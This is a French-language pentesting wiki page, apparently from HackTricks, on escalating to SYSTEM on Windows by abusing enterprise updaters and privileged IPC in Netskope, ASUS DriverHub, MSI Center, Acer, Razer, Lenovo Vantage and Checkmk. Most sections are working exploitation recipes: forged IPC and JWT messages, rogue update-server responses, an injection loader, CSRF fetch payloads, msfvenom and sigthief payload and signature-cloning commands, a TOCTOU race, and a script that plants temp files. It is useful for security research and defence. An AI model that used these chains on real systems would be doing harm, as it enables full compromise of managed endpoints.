# <span class="translation-source-anchor" id="abusing-enterprise-auto-updaters-and-privileged-ipc-eg-netskope-asus--msi"></span>Abus des mécanismes de mise à jour automatique d’entreprise et de l’IPC privilégiée (p. ex. Netskope, ASUS et MSI)

{{#include ../../banners/hacktricks-training.md}}

Cette page généralise une catégorie de chaînes d’escalade de privilèges locaux sous Windows observées dans des agents de terminaux et des outils de mise à jour d’entreprise qui exposent une interface IPC facile d’accès et un processus de mise à jour privilégié. Un exemple représentatif est Netskope Client pour Windows < R129 (CVE-2025-0309), où un utilisateur disposant de faibles privilèges peut forcer l’inscription auprès d’un serveur contrôlé par un attaquant, puis lui faire livrer un MSI malveillant que le service SYSTEM installe.<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

Principales idées réutilisables contre des produits similaires :
- Abuser de l’IPC localhost d’un service privilégié pour forcer une nouvelle inscription ou reconfiguration auprès d’un serveur contrôlé par un attaquant.
- Implémenter les points de terminaison de mise à jour du fournisseur, livrer une autorité de certification racine de confiance malveillante et diriger le programme de mise à jour vers un paquet malveillant « signé ».
- Contourner les vérifications faibles du signataire (listes d’autorisation CN), les indicateurs de condensat facultatifs et les propriétés MSI trop permissives.
- Si l’IPC est « chiffrée », dériver la clé/l’IV à partir d’identifiants de machine lisibles par tous et stockés dans le registre.
- Si le service limite les appelants selon le chemin de l’image ou le nom du processus, injecter du code dans un processus autorisé ou en lancer un en état suspendu, puis amorcer votre DLL au moyen d’une modification minimale du contexte de thread.

Les services TCP locaux personnalisés méritent le même examen de l’identité et des limites d’entrée, même lorsqu’ils exigent un code PIN ou un autre justificatif d’application. Associez l’écouteur à son processus et à son compte de service effectif, puis examinez le binaire/la version réellement déployé et vérifiez si la longueur des champs contrôlés par l’appelant est vérifiée avant leur copie dans des tampons de taille fixe ou leur utilisation pour construire une commande de processus enfant. [Les recommandations de Microsoft sur les dépassements de tampon](https://learn.microsoft.com/en-us/windows/win32/secbp/avoiding-buffer-overruns) expliquent pourquoi les entrées externes non vérifiées sont dangereuses dans du code natif privilégié. Un écouteur de bouclage, un justificatif codé en dur ou un nom de processus ne suffisent pas à établir l’existence d’une corruption mémoire ou d’une exécution en tant que SYSTEM ; l’accessibilité, l’autorisation, le chemin de code et les mesures d’atténuation restent des conditions distinctes. Privilégiez une énumération passive de routine plutôt que l’envoi à un service actif de données dont la longueur pourrait provoquer un plantage.

---
## <span class="translation-source-anchor" id="1-forcing-enrollment-to-an-attacker-server-via-localhost-ipc"></span>1) Forcer l’inscription auprès d’un serveur contrôlé par un attaquant via IPC localhost

De nombreux agents comprennent un processus d’interface utilisateur en mode utilisateur qui communique avec un service SYSTEM via TCP localhost à l’aide de JSON.

Observé dans Netskope :
- Interface utilisateur : stAgentUI (intégrité faible) ↔ Service : stAgentSvc (SYSTEM)
- ID de commande IPC 148 : IDP_USER_PROVISIONING_WITH_TOKEN

Déroulement de l’exploitation :
1) Créez un jeton d’inscription JWT dont les revendications contrôlent l’hôte principal (p. ex. AddonUrl). Utilisez alg=None pour qu’aucune signature ne soit requise.
2) Envoyez le message IPC qui invoque la commande de provisionnement avec votre JWT et le nom du locataire :

```json
{
  "148": {
    "idpTokenValue": "<JWT with AddonUrl=attacker-host; header alg=None>",
    "tenantName": "TestOrg"
  }
}
```

3) Le service commence à contacter votre serveur malveillant pour l’inscription/la configuration, par exemple :
- /v1/externalhost?service=enrollment
- /config/user/getbrandingbyemail

Notes:
- Si la vérification de l’appelant repose sur le chemin ou le nom, émettez la requête depuis un binaire fournisseur autorisé (voir §4).<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="network-exposed-management-ipc"></span>IPC de gestion exposé au réseau

Cette frontière de confiance ne se limite pas toujours à localhost. Dans le cas signalé de MyReport Updater 2.1.1, un service `LocalSystem` était à l’écoute sur toutes les interfaces et acceptait une modification de configuration gRPC non authentifiée concernant l’hôte de référence, le port et le mode de fonctionnement. Pour la variante distante, l’accès réseau à l’écouteur et l’accès sortant du service vers la référence choisie étaient tous deux nécessaires. Évaluez ces aspects indépendamment de la possibilité pour le flux ultérieur du paquet de franchir la frontière d’écriture de fichiers.<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-hijacking-the-update-channel-to-run-code-as-system"></span>2) Détourner le canal de mise à jour pour exécuter du code en tant que SYSTEM

Une fois que le client communique avec votre serveur, implémentez les points de terminaison attendus et redirigez-le vers un MSI malveillant. Séquence type :

1) /v2/config/org/clientconfig → Renvoyez une configuration JSON avec un intervalle de mise à jour très court, par exemple :
```json
{
  "clientUpdate": { "updateIntervalInMin": 1 },
  "check_msi_digest": false
}
```
2) /config/ca/cert → Renvoyez un certificat d’autorité de certification au format PEM. Le service l’installe dans le magasin des autorités racines de confiance de l’ordinateur local.
3) /v2/checkupdate → Fournissez des métadonnées pointant vers un MSI malveillant et une fausse version.

Contournement des vérifications courantes observées sur le terrain :
- Liste d’autorisation du CN du signataire : le service peut uniquement vérifier que le CN du sujet est égal à « netSkope Inc » ou « Netskope, Inc. ». Votre autorité de certification frauduleuse peut délivrer un certificat feuille avec ce CN et signer le MSI.
- Propriété CERT_DIGEST : incluez une propriété MSI inoffensive nommée CERT_DIGEST. Aucune vérification n’est effectuée à l’installation.
- Vérification facultative du condensat : un indicateur de configuration (par exemple, check_msi_digest=false) désactive la validation cryptographique supplémentaire.

Résultat : le service SYSTEM installe votre MSI depuis
C:\ProgramData\Netskope\stAgent\data\*.msi
et exécute du code arbitraire en tant que NT AUTHORITY\SYSTEM.<sup>[[1]](#references)[[2]](#references)</sup>

Leçon sur le contournement des correctifs : si un fournisseur réagit en autorisant une courte liste de domaines « de confiance » au lieu d’authentifier cryptographiquement la source de mise à jour, recherchez des redirecteurs ou des proxys inverses appartenant au fournisseur qui vous permettent toujours de rediriger le trafic. Dans le cas de Netskope, des recherches publiques ultérieures ont montré qu’une liste d’autorisation datant de l’ère R129 pouvait toujours être exploitée via `rproxy.goskope.com`, qui relayait du contenu Azure App Service contrôlé par un attaquant. Considérez les listes d’autorisation de noms d’hôte comme un ralentisseur, et non comme une frontière de confiance.<sup>[[14]](#references)</sup>

Un autre mode de défaillance consiste en des **métadonnées de paquet cohérentes entre elles, mais non authentifiées**. Dans le cas de MyReport, une référence contrôlée par l’attaquant servait une archive modifiée, tandis qu’un intermédiaire modifiait le condensat MD5 et les réponses de taille du fournisseur avant qu’elles n’atteignent le programme de mise à jour. La concordance de ces valeurs vérifiait la cohérence des réponses, et non leur origine fournisseur ; aucune collision MD5 n’était nécessaire. Un répertoire d’installation choisi par l’appelant a ensuite transformé l’extraction privilégiée en frontière d’écriture de fichiers. La primitive de chargement de DLL qui en résulte est abordée dans [le chaînage d’une écriture de fichier arbitraire avec le détournement de DLL](dll-hijacking/#chaining-an-arbitrary-file-write-into-a-missing-dll-hijack).<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="3-forging-encrypted-ipc-requests-when-present"></span>3) Forger des requêtes IPC chiffrées (le cas échéant)

À partir de R127, Netskope a encapsulé le JSON IPC dans un champ encryptData ressemblant à du Base64. La rétro-ingénierie a révélé un chiffrement AES dont la clé et le vecteur d’initialisation (IV) sont dérivés de valeurs du registre lisibles par tout utilisateur :
- Clé = HKLM\SOFTWARE\NetSkope\Provisioning\nsdeviceidnew
- IV  = HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProductID

Les attaquants peuvent reproduire le chiffrement et envoyer des commandes chiffrées valides depuis un compte utilisateur standard.<sup>[[1]](#references)[[2]](#references)</sup> Conseil général : si un agent se met soudainement à « chiffrer » son IPC, recherchez des identifiants d’appareil, des GUID de produit et des identifiants d’installation sous HKLM, susceptibles de servir de matériau.

---
## <span class="translation-source-anchor" id="4-bypassing-ipc-caller-allow-lists-pathname-checks"></span>4) Contourner les listes d’autorisation des appelants IPC (vérification du chemin/nom)

Certains services tentent d’authentifier le pair en déterminant le PID de la connexion TCP et en comparant le chemin/nom de l’image à une liste d’autorisation de binaires du fournisseur situés sous Program Files (par ex. stagentui.exe, bwansvc.exe, epdlp.exe).

Deux méthodes pratiques de contournement :
- Injecter une DLL dans un processus autorisé (par ex. nsdiag.exe) et faire transiter les communications IPC par celui-ci.
- Lancer un binaire autorisé en état suspendu et amorcer votre DLL proxy sans CreateRemoteThread (voir §5) afin de satisfaire aux règles anti-altération imposées par le pilote.<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="5-tamper-protection-friendly-injection-suspended-process--ntcontinue-patch"></span>5) Injection compatible avec la protection contre l’altération : processus suspendu + correctif NtContinue

Les produits sont souvent fournis avec un pilote minifiltre/de rappels OB (par ex. Stadrv) qui retire les droits dangereux des handles vers les processus protégés :
- Processus : supprime PROCESS_TERMINATE, PROCESS_CREATE_THREAD, PROCESS_VM_READ, PROCESS_DUP_HANDLE, PROCESS_SUSPEND_RESUME
- Thread : limite les droits à THREAD_GET_CONTEXT, THREAD_QUERY_LIMITED_INFORMATION, THREAD_RESUME, SYNCHRONIZE

Voici un chargeur fiable en mode utilisateur qui respecte ces contraintes :
1) Créer un processus avec un binaire du fournisseur à l’aide de CREATE_SUSPENDED.
2) Obtenir les handles auxquels vous avez encore droit : PROCESS_VM_WRITE | PROCESS_VM_OPERATION sur le processus, ainsi qu’un handle de thread avec THREAD_GET_CONTEXT/THREAD_SET_CONTEXT (ou simplement THREAD_RESUME si vous appliquez le correctif au code à un RIP connu).
3) Remplacer ntdll!NtContinue (ou une autre fonction de transition précoce dont le mappage est garanti) par un petit stub qui appelle LoadLibraryW avec le chemin de votre DLL, puis revient à l’exécution précédente.
4) Appeler ResumeThread pour exécuter votre stub dans le processus et charger votre DLL.

Comme vous n’avez jamais utilisé PROCESS_CREATE_THREAD ni PROCESS_SUSPEND_RESUME sur un processus déjà protégé (vous l’avez créé), la stratégie du pilote est respectée.<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="6-practical-tooling"></span>6) Outils pratiques
- NachoVPN (plugin Netskope) automatise la création d’une autorité de certification pirate, la signature d’un MSI malveillant et la mise à disposition des points de terminaison nécessaires : /v2/config/org/clientconfig, /config/ca/cert, /v2/checkupdate.<sup>[[3]](#references)</sup>
- UpSkope est un client IPC personnalisé qui génère des messages IPC arbitraires (éventuellement chiffrés par AES) et intègre l’injection dans un processus suspendu afin que les communications proviennent d’un binaire autorisé.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="7-fast-triage-workflow-for-unknown-updateripc-surfaces"></span>7) Procédure de triage rapide pour les surfaces de mise à jour/IPC inconnues

Face à un nouvel agent de point de terminaison ou à une suite utilitaire de carte mère, un rapide examen suffit généralement pour déterminer s’il s’agit d’une cible d’élévation de privilèges prometteuse :<sup>[[6]](#references)</sup>

1) Recenser les services en écoute sur l’interface loopback et les associer aux processus du fournisseur :

```powershell
Get-NetTCPConnection -State Listen |
  Where-Object {$_.LocalAddress -in @('127.0.0.1', '::1', '0.0.0.0', '::')} |
  Select-Object LocalAddress,LocalPort,OwningProcess,
    @{n='Process';e={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Path}}
```

2) Recenser les canaux nommés susceptibles de présenter un intérêt :

```powershell
[System.IO.Directory]::GetFiles("\\.\pipe\") | Select-String -Pattern 'asus|msi|razer|acer|agent|update'
```

3) Examiner les données de routage stockées dans le registre et utilisées par les serveurs IPC à base de plug-ins :

```powershell
Get-ChildItem 'HKLM:\SOFTWARE\WOW6432Node\MSI\MSI Center\Component' |
  Select-Object PSChildName
```

4) Commencer par extraire les noms des points de terminaison, les clés JSON et les ID de commande du client en mode utilisateur. Les interfaces Electron/.NET empaquetées divulguent souvent le schéma complet :

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.js','C:\Program Files\Vendor\**\*.dll' `
  -Pattern '127.0.0.1|localhost|UpdateApp|checkupdate|NamedPipe|LaunchProcess|Origin'
```

5) Rechercher le véritable critère de confiance, et pas seulement le chemin de code qui finit par lancer le processus :

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.exe','C:\Program Files\Vendor\**\*.dll','C:\Program Files\Vendor\**\*.js' `
  -Pattern 'WinVerifyTrust|CryptQueryObject|Origin|Referer|Subject|CN=|ExecuteTask|LaunchProcess|CreateProcessAsUser'
```

Motifs à examiner en priorité :
- `CryptQueryObject`/analyse de certificats sans `WinVerifyTrust` signifie généralement que « le certificat existe » a été assimilé à « le certificat est approuvé », ce qui permet le clonage de certificats ou d’autres astuces de faux signataire.
- Les vérifications de sous-chaînes ou de suffixes sur `Origin`, `Referer`, les URL de téléchargement, les noms de processus ou les CN de signataire ne constituent pas une authentification. `contains(".vendor.com")` est généralement exploitable avec des domaines ressemblants contrôlés par l’attaquant.
- Si l’interface graphique aux privilèges faibles décide que « le fichier est fiable » et que le courtier SYSTEM se contente d’utiliser ce résultat, modifier ou réimplémenter la DLL/le JS côté client suffit souvent à contourner entièrement la séparation (validation dissociée à la manière de Razer).
- Si le courtier copie une charge utile dans `%TEMP%`/`C:\Windows\Temp`, puis la valide ou la planifie depuis cet emplacement, recherchez immédiatement les fenêtres de remplacement TOCTOU ainsi que les modules de plug-in frères qui exposent d’autres wrappers `ExecuteTask()` aux vérifications moins strictes.<sup>[[6]](#references)</sup>

Pour les cibles qui utilisent beaucoup les canaux nommés, PipeViewer permet de repérer rapidement les ACL faibles et les canaux accessibles à distance, avant de commencer à rétroconcevoir le protocole en détail.<sup>[[11]](#references)</sup>

Si la cible authentifie les appelants uniquement à l’aide du PID, du chemin de l’image ou du nom du processus, considérez cela comme un simple obstacle, et non comme une véritable protection : l’injection dans le client légitime, ou l’établissement de la connexion depuis un processus autorisé, suffit souvent à satisfaire les vérifications du serveur. Pour les canaux nommés en particulier, [cette page sur l’usurpation de client et l’exploitation des canaux](named-pipe-client-impersonation.md) décrit le mécanisme plus en détail.

Pour un **courtier privilégié de nettoyage ou de restauration**, examinez la frontière de confiance des chemins ainsi que l’ACL du canal. Un appelant aux privilèges inférieurs peut être en mesure de choisir une destination de restauration ou de renommer un artefact de sauvegarde intermédiaire dans un répertoire partagé, même si l’exécutable du service et son répertoire d’installation sont protégés. Vérifiez séparément que l’appelant peut accéder à la commande de restauration, modifier précisément le fichier d’entrée intermédiaire ou son nom, que le courtier s’exécute sous une identité plus privilégiée et que son opération de restauration écrit bien dans le chemin protégé sélectionné. Un répertoire de préparation accessible en écriture ou un canal lisible ne suffit pas à établir l’existence d’une écriture arbitraire privilégiée ; le mappage de destination et le comportement du service doivent être examinés dans le code ou testés de manière contrôlée. N’exécutez pas de commande de nettoyage inconnue pendant un inventaire passif, car elle risque de supprimer des fichiers utilisateur.

---
## <span class="translation-source-anchor" id="8-modular-add-in-brokers-authenticated-only-by-vendor-signatures-lenovo-vantage-pattern"></span>8) Courtiers d’extensions modulaires authentifiés uniquement par les signatures du fournisseur (modèle Lenovo Vantage)

Une variante plus récente à rechercher est le **courtier RPC à client signé** : un processus de bureau Lenovo signé aux privilèges faibles communique avec un service SYSTEM, qui achemine les commandes JSON vers un ensemble d’extensions décrites en XML sous `%ProgramData%`. Une fois l’exécution de code obtenue **dans n’importe quel client signé accepté**, chaque contrat `runas="system"` fait partie de la surface d’attaque.<sup>[[15]](#references)</sup>

Primitives de grande valeur observées dans les recherches sur Lenovo Vantage :
- **Faire confiance à l’appelant parce qu’il est signé par le fournisseur** : des chercheurs ont obtenu un contexte authentifié en copiant un EXE signé par Lenovo dans un répertoire accessible en écriture et en déclenchant un chargement latéral de DLL (`profapi.dll`) afin d’exécuter du code arbitraire dans un client déjà approuvé par le service.
- **Découverte de la surface d’attaque par les manifestes** : les modules complémentaires sont déclarés sous `C:\ProgramData\Lenovo\Vantage\Addins\*.xml` ; plusieurs contrats s’exécutent en tant que `SYSTEM`, donc l’énumération de ces manifestes révèle souvent les véritables commandes privilégiées plus rapidement que la rétro-ingénierie du courtier lui-même.
- **Bogues propres à chaque commande derrière le canal authentifié** : une fois à l’intérieur du client de confiance, les recherches publiques ont mis au jour des traversées de répertoires et des conditions de concurrence dans les commandes de mise à jour et d’installation, l’exploitation de SQL brut dans des bases de données de paramètres privilégiées et des vérifications de chemin de registre fondées sur des sous-chaînes, qui permettaient des écritures en dehors de la ruche prévue.

Reconnaissance utile sur une cible :

```powershell
Get-ChildItem "$env:ProgramData\Lenovo\Vantage\Addins" -Filter *.xml |
  Select-String -Pattern 'runas="system"|<name>|<namespace>'
```

```powershell
Select-String -Path 'C:\Program Files\Lenovo\**\*.dll','C:\Program Files\Lenovo\**\*.exe' `
  -Pattern 'contract|command|payload|DeleteTable|DeleteSetting|Set-KeyChildren|DownloadAndInstallAppComponent|InstallOnly'
```

En pratique : dès qu’une suite d’outils auxiliaires expose un courtier qui authentifie d’abord le **processus appelant** , puis distribue les appels à des dizaines de commandes de modules ou de compléments, ne vous arrêtez pas après avoir contourné le contrôle de confiance initial. Extrayez la table des manifestes/contrats et testez séparément chaque commande à privilèges élevés ; le canal authentifié dissimule généralement plusieurs bogues de second niveau.

---
## <span class="translation-source-anchor" id="1-browser-to-localhost-csrf-against-privileged-http-apis-asus-driverhub"></span>1) CSRF du navigateur vers localhost contre des API HTTP privilégiées (ASUS DriverHub)

DriverHub fournit un service HTTP en mode utilisateur (ADU.exe) sur 127.0.0.1:53000 qui attend des appels du navigateur provenant de https://driverhub.asus.com. Le filtre d’origine se contente d’effectuer `string_contains(".asus.com")` sur l’en-tête Origin et les URL de téléchargement exposées par `/asus/v1.0/*`. Tout hôte contrôlé par un attaquant, tel que `https://driverhub.asus.com.attacker.tld`, passe donc la vérification et peut envoyer des requêtes modifiant l’état depuis JavaScript.<sup>[[6]](#references)</sup> Voir [les bases du CSRF](../../pentesting-web/csrf-cross-site-request-forgery.md) pour d’autres méthodes de contournement.

Déroulement pratique :
1) Enregistrez un domaine contenant `.asus.com` et hébergez-y une page Web malveillante.
2) Utilisez `fetch` ou XHR pour appeler un point de terminaison privilégié (par exemple, `Reboot`, `UpdateApp`) sur `http://127.0.0.1:53000`.
3) Envoyez le corps JSON attendu par le gestionnaire : le JavaScript compilé de l’interface affiche le schéma ci-dessous.

```javascript
fetch("http://127.0.0.1:53000/asus/v1.0/Reboot", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ Event: [{ Cmd: "Reboot" }] })
});
```

Même l’interface CLI PowerShell présentée ci-dessous fonctionne lorsque l’en-tête Origin est usurpé pour prendre la valeur de confiance :

```powershell
Invoke-WebRequest -Uri "http://127.0.0.1:53000/asus/v1.0/Reboot" -Method Post \
  -Headers @{Origin="https://driverhub.asus.com"; "Content-Type"="application/json"} \
  -Body (@{Event=@(@{Cmd="Reboot"})}|ConvertTo-Json)
```

Toute visite du site de l’attaquant dans un navigateur devient donc une CSRF locale en un clic (ou sans clic via `onload`) qui commande un outil auxiliaire exécuté en tant que SYSTEM.

---
## <span class="translation-source-anchor" id="2-insecure-code-signing-verification--certificate-cloning-asus-updateapp"></span>2) Vérification non sécurisée de la signature du code et clonage de certificat (ASUS UpdateApp)

`/asus/v1.0/UpdateApp` télécharge des exécutables arbitraires définis dans le corps JSON et les met en cache dans `C:\ProgramData\ASUS\AsusDriverHub\SupportTemp`. La validation de l’URL de téléchargement réutilise la même logique fondée sur les sous-chaînes ; `http://updates.asus.com.attacker.tld:8000/payload.exe` est donc accepté. Après le téléchargement, ADU.exe vérifie simplement que le fichier PE contient une signature et que la chaîne Subject correspond à ASUS avant de l’exécuter : aucune vérification `WinVerifyTrust`, aucune validation de chaîne.

Pour exploiter cette séquence :
1) Créez une charge utile (par exemple, `msfvenom -p windows/exec CMD=notepad.exe -f exe -o payload.exe`).
2) Clonez le signataire d’ASUS dans celle-ci (par exemple, `python sigthief.py -i ASUS-DriverHub-Installer.exe -t payload.exe -o pwn.exe`).
3) Hébergez `pwn.exe` sur un domaine trompeusement similaire contenant `.asus.com`, puis déclenchez UpdateApp au moyen du CSRF navigateur décrit ci-dessus.

Comme les filtres Origin et URL reposent tous deux sur des sous-chaînes et que la vérification du signataire ne fait que comparer des chaînes, DriverHub télécharge le binaire de l’attaquant et l’exécute dans son contexte élevé.<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk"></span>1) TOCTOU dans les chemins de copie et d’exécution du programme de mise à jour (MSI Center CMD_AutoUpdateSDK)

Le service SYSTEM de MSI Center expose un protocole TCP où chaque trame est `4-byte ComponentID || 8-byte CommandID || ASCII arguments`. Le composant principal (ID de composant `0f 27 00 00`) fournit `CMD_AutoUpdateSDK = {05 03 01 08 FF FF FF FC}`. Son gestionnaire :
1) Copie l’exécutable fourni dans `C:\Windows\Temp\MSI Center SDK.exe`.
2) Vérifie la signature via `CS_CommonAPI.EX_CA::Verify` (le sujet du certificat doit être égal à « MICRO-STAR INTERNATIONAL CO., LTD. » et `WinVerifyTrust` doit réussir).
3) Crée une tâche planifiée qui exécute le fichier temporaire en tant que SYSTEM avec des arguments contrôlés par l’attaquant.

Le fichier copié n’est pas verrouillé entre la vérification et `ExecuteTask()`. Un attaquant peut :
- Envoyer la trame A pointant vers un binaire légitime signé par MSI (ce qui garantit la réussite de la vérification de signature et la mise en file d’attente de la tâche).
- La faire entrer en course avec des messages répétés de trame B pointant vers une charge utile malveillante, qui écrasent `MSI Center SDK.exe` juste après la fin de la vérification.

Lorsque le planificateur se déclenche, il exécute la charge utile écrasée en tant que SYSTEM, bien que le fichier d’origine ait été validé. Une exploitation fiable utilise deux goroutines ou threads qui envoient continuellement CMD_AutoUpdateSDK jusqu’à remporter la fenêtre TOCTOU.<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-abusing-custom-system-level-ipc--impersonation-msi-center--acer-control-centre"></span>2) Abus des mécanismes IPC personnalisés au niveau SYSTEM et de l’emprunt d’identité (MSI Center + Acer Control Centre)

### <span class="translation-source-anchor" id="msi-center-tcp-command-sets"></span>Ensembles de commandes TCP de MSI Center
- Chaque plug-in/DLL chargé par `MSI.CentralServer.exe` reçoit un ID de composant stocké sous `HKLM\SOFTWARE\MSI\MSI_CentralServer`. Les 4 premiers octets d’une trame sélectionnent ce composant, ce qui permet aux attaquants d’acheminer des commandes vers des modules arbitraires.
- Les plug-ins peuvent définir leurs propres exécuteurs de tâches. `Support\API_Support.dll` expose `CMD_Common_RunAMDVbFlashSetup = {05 03 01 08 01 00 03 03}` et appelle directement `API_Support.EX_Task::ExecuteTask()` sans **aucune validation de signature** — n’importe quel utilisateur local peut lui indiquer `C:\Users\<user>\Desktop\payload.exe` et obtenir de façon déterministe une exécution en tant que SYSTEM.
- La capture du trafic de bouclage avec Wireshark ou l’instrumentation des binaires .NET dans dnSpy révèle rapidement la correspondance entre composants et commandes ; des clients personnalisés en Go/Python peuvent ensuite rejouer les trames.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="acer-control-centre-named-pipes--impersonation-levels"></span>Canaux nommés et niveaux d’emprunt d’identité d’Acer Control Centre
- `ACCSvc.exe` (SYSTEM) expose `\\.\pipe\treadstone_service_LightMode`, et sa liste de contrôle d’accès discrétionnaire autorise les clients distants (par exemple `\\TARGET\pipe\treadstone_service_LightMode`). L’envoi de l’ID de commande `7` avec un chemin de fichier déclenche la routine du service qui lance des processus.
- La bibliothèque cliente sérialise un octet terminateur magique (113) avec les arguments. L’instrumentation dynamique avec Frida/`TsDotNetLib` (voir [Outils et méthodes de base pour la rétro-ingénierie](../../reversing/reversing-tools-basic-methods/README.md) pour des conseils d’instrumentation) montre que le gestionnaire natif convertit cette valeur en un `SECURITY_IMPERSONATION_LEVEL` et un SID d’intégrité avant d’appeler `CreateProcessAsUser`.
- Remplacer 113 (`0x71`) par 114 (`0x72`) fait passer dans la branche générique, qui conserve le jeton SYSTEM complet et définit un SID de haute intégrité (`S-1-16-12288`). Le binaire lancé s’exécute donc en tant que SYSTEM sans restriction, en local comme d’une machine à l’autre.
- Combinez cela avec l’option d’installation exposée (`Setup.exe -nocheck`) pour mettre en place ACC, même sur des machines virtuelles de laboratoire, et tester le canal sans matériel du fabricant.<sup>[[6]](#references)</sup>

Ces bogues IPC montrent pourquoi les services localhost doivent imposer une authentification mutuelle (SID ALPC, filtres `ImpersonationLevel=Impersonation`, filtrage des jetons) et pourquoi l’assistant « exécuter un binaire arbitraire » de chaque module doit appliquer les mêmes vérifications de signature.

---
## <span class="translation-source-anchor" id="3-comipc-elevator-helpers-backed-by-weak-user-mode-validation-razer-synapse-4"></span>3) Assistants « élévateur » COM/IPC reposant sur une validation faible en mode utilisateur (Razer Synapse 4)

Razer Synapse 4 a ajouté un autre modèle utile à cette famille : un utilisateur disposant de faibles privilèges peut demander à un assistant COM de lancer un processus via `RzUtility.Elevator`, tandis que la décision de confiance est déléguée à une DLL en mode utilisateur (`simple_service.dll`) au lieu d’être appliquée de manière robuste dans le périmètre privilégié.

Chemin d’exploitation observé :
- Instancier l’objet COM `RzUtility.Elevator`.
- Appeler `LaunchProcessNoWait(<path>, "", 1)` pour demander le lancement avec élévation de privilèges.
- Dans le PoC public, le contrôle de signature PE intégré à `simple_service.dll` est neutralisé avant l’envoi de la requête, ce qui permet de lancer un exécutable arbitraire choisi par l’attaquant.<sup>[[6]](#references)[[10]](#references)</sup>

Invocation PowerShell minimale :

```powershell
$com = New-Object -ComObject 'RzUtility.Elevator'
$com.LaunchProcessNoWait("C:\Users\Public\payload.exe", "", 1)
```

Conclusion générale : lorsque vous analysez des suites d’« assistants », ne vous limitez pas au TCP sur localhost ou aux canaux nommés. Recherchez des classes COM dont le nom contient des termes comme `Elevator`, `Launcher`, `Updater` ou `Utility`, puis vérifiez si le service privilégié valide lui-même le binaire cible ou s’il se contente de faire confiance à un résultat calculé par une DLL cliente en mode utilisateur qui peut être modifiée. Ce modèle ne se limite pas à Razer : toute architecture répartie dans laquelle le courtier hautement privilégié se fie à une décision d’autorisation ou de refus provenant du côté moins privilégié constitue une piste potentielle d’élévation de privilèges.


---
## <span class="translation-source-anchor" id="predictable-temp-script-execution-during-msi-repair-checkmk-agent--cve-2024-0670"></span>Exécution d’un script temporaire au nom prévisible lors de la réparation MSI (Checkmk Agent / CVE-2024-0670)

Certains agents Windows exécutent encore des actions privilégiées en écrivant un fichier `.cmd` temporaire dans `C:\Windows\Temp`, puis en l’exécutant en tant que `SYSTEM`. Si le nom de fichier est prévisible et que le service ne recrée pas les fichiers existants de manière sûre, un utilisateur disposant de faibles privilèges peut créer à l’avance le futur fichier temporaire en **lecture seule** et amener le processus privilégié à exécuter un contenu contrôlé par l’attaquant plutôt que son propre script.

Observé dans les versions vulnérables de Checkmk Agent :
- motif du fichier temporaire : `cmk_all_<PID>_1.cmd`
- branches concernées : `2.0.0`, `2.1.0`, `2.2.0`
- déclencheur : **réparation** MSI du package d’agent mis en cache<sup>[[8]](#references)[[9]](#references)</sup>

Flux de travail pratique :
1. Estimez une plage réaliste de PID à partir des PID actuels ou du PID de l’agent en cours d’exécution.
2. Écrivez une courte charge utile `.cmd` en **ASCII** (`Set-Content -Encoding Ascii` ou redirection de `cmd.exe` ; évitez la sortie PowerShell UTF-16 pour les fichiers batch).
3. Déployez `C:\Windows\Temp\cmk_all_<PID>_1.cmd` sur la plage de valeurs candidates et marquez chaque fichier en lecture seule.
4. Déclenchez la réparation du MSI mis en cache afin que le service privilégié tente de recréer le script temporaire, puis l’exécute.<sup>[[7]](#references)</sup>

```powershell
Set-Content -Path C:\ProgramData\payload.cmd -Encoding Ascii -Value "@echo off`nwhoami > C:\ProgramData\proof.txt"
1..10000 | ForEach-Object {
  Copy-Item C:\ProgramData\payload.cmd "C:\Windows\Temp\cmk_all_${_}_1.cmd"
  Set-ItemProperty "C:\Windows\Temp\cmk_all_${_}_1.cmd" -Name IsReadOnly -Value $true
}
```

Si le produit vulnérable est installé avec Windows Installer, retrouvez le nom du produit correspondant au MSI au nom aléatoire mis en cache dans `C:\Windows\Installer` avant de déclencher la réparation :<sup>[[7]](#references)</sup>

```powershell
Get-ChildItem "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\UserData\S-1-5-18\Products\*\InstallProperties" |
  ForEach-Object {
    $p = Get-ItemProperty $_.PSPath
    [PSCustomObject]@{Name=$p.DisplayName; Pkg=$p.LocalPackage}
  } | Where-Object Name -like "*Check MK Agent*"

msiexec /fa C:\Windows\Installer\<cached-agent>.msi
```

Remarques opérationnelles :
- `qwinsta` est utile lorsque `msiexec /fa` échoue depuis un shell WinRM non interactif et que vous devez déterminer si une session de bureau existante ou déconnectée peut déclencher correctement la réparation.<sup>[[7]](#references)</sup>
- Ce schéma s’applique aussi à d’autres agents de terminaux et programmes de mise à jour qui **placent des scripts temporaires dans des emplacements accessibles en écriture à tous, puis les exécutent avec les privilèges SYSTEM**. Recherchez les noms prévisibles, l’absence de création exclusive et les flux de réparation/mise à jour pouvant être déclenchés à la demande.

### <span class="translation-source-anchor" id="interactive-installer-repair-and-privileged-console"></span>Réparation interactive de l’installateur et console privilégiée

